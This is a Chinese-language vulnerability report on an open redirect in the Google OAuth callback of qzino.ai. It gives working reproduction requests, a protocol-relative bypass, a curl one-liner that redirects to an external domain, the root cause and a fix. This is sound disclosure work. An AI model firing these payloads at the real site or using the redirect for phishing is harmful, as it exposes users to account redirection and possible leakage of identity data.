# qzino.ai Google OAuth 回调开放重定向

## 结论
`GET /api/google-login` 把 `state` 当 JSON 解析，取 `state.domainName` 原样拼 302 跳转前缀：

```
<state.domainName>/auth?googleId=<..>&email=<..>&route=<..>
```

无白名单、无同源校验、无 scheme 校验；`code` 任意值（如 `test`）即可触发，说明重定向发生在 token 交换结果之外。参数无顺序/额外签名要求。

## 复现（匿名，无需 Cookie）

```
# 1) 任意外部域
GET /api/google-login?code=test&state=%7B%22domainName%22%3A%22https%3A%2F%2Fexample.org%22%2C%22route%22%3A%22%2Ffoo%22%7D HTTP/2
Host: qzino.ai

HTTP/2 302
location: https://example.org/auth?googleId=undefined&email=undefined&route=%2F

# 2) 协议相对绕过
GET /api/google-login?code=test&state=%7B%22domainName%22%3A%22%2F%2Fexample.org%22%7D HTTP/2
Host: qzino.ai

HTTP/2 302
location: //example.org/auth?googleId=undefined&email=undefined&route=%2F

# 3) 对照：state 非 JSON
GET /api/google-login?code=test&state=test HTTP/2
Host: qzino.ai

HTTP/2 302
location: undefined/auth?googleId=undefined&email=undefined&route=%2F
```

curl 一行版：

```bash
curl -sS --noproxy '*' -D - -o /dev/null \
 'https://qzino.ai/api/google-login?code=test&state=%7B%22domainName%22%3A%22https%3A%2F%2Fexample.org%22%7D'
```

## 根因
登录入口 `GET /google-auth/` 302 到 Google 时，`state` 就是服务端自签的同一结构：

```
location: https://accounts.google.com/o/oauth2/v2/auth?response_type=code
  &redirect_uri=https%3A%2F%2Fqzino.ai%2Fapi%2Fgoogle-login
  &scope=email%20profile
  &state=%7B%22domainName%22%3A%22https%3A%2F%2Fqzino.ai%22%7D
  &client_id=722641745928-l29q0l74mk27vnggv5q29r2n8vk69jh3.apps.googleusercontent.com
```

回调端把该字段当“可信输入”直接用于跳转，但 state 全程由客户端持有、可任意伪造。

## 影响
- 可信域名上的开放重定向（钓鱼/OAuth 流程转向）。
- 服务端拼出的 `googleId`、`email`、`route` 会随 Location 一并带到攻击者域；有效 code 流程下这两个字段可能对应真实身份，需以真实 code 流程单独验证（本轮仅见 `undefined`）。

## 判据 / 注意
- 判据只看原始 `location` 头的主机，不要看浏览器最终地址（会自动补 scheme）。
- 必做 `state=test` 对照：前缀变 `undefined` 才能证明拼接源是 `domainName`。
- state 必须整体 URL 编码，否则查询串被截断。
- 回归测试时用 `--noproxy '*'`，系统代理会导致判定失真。

## 修复建议
`domainName` 走固定白名单（枚举自有域名）或直接丢弃，state 只用于 CSRF 校验（签名 + 一次性），跳转目标从服务端会话读取；`route` 同样做站内相对路径校验。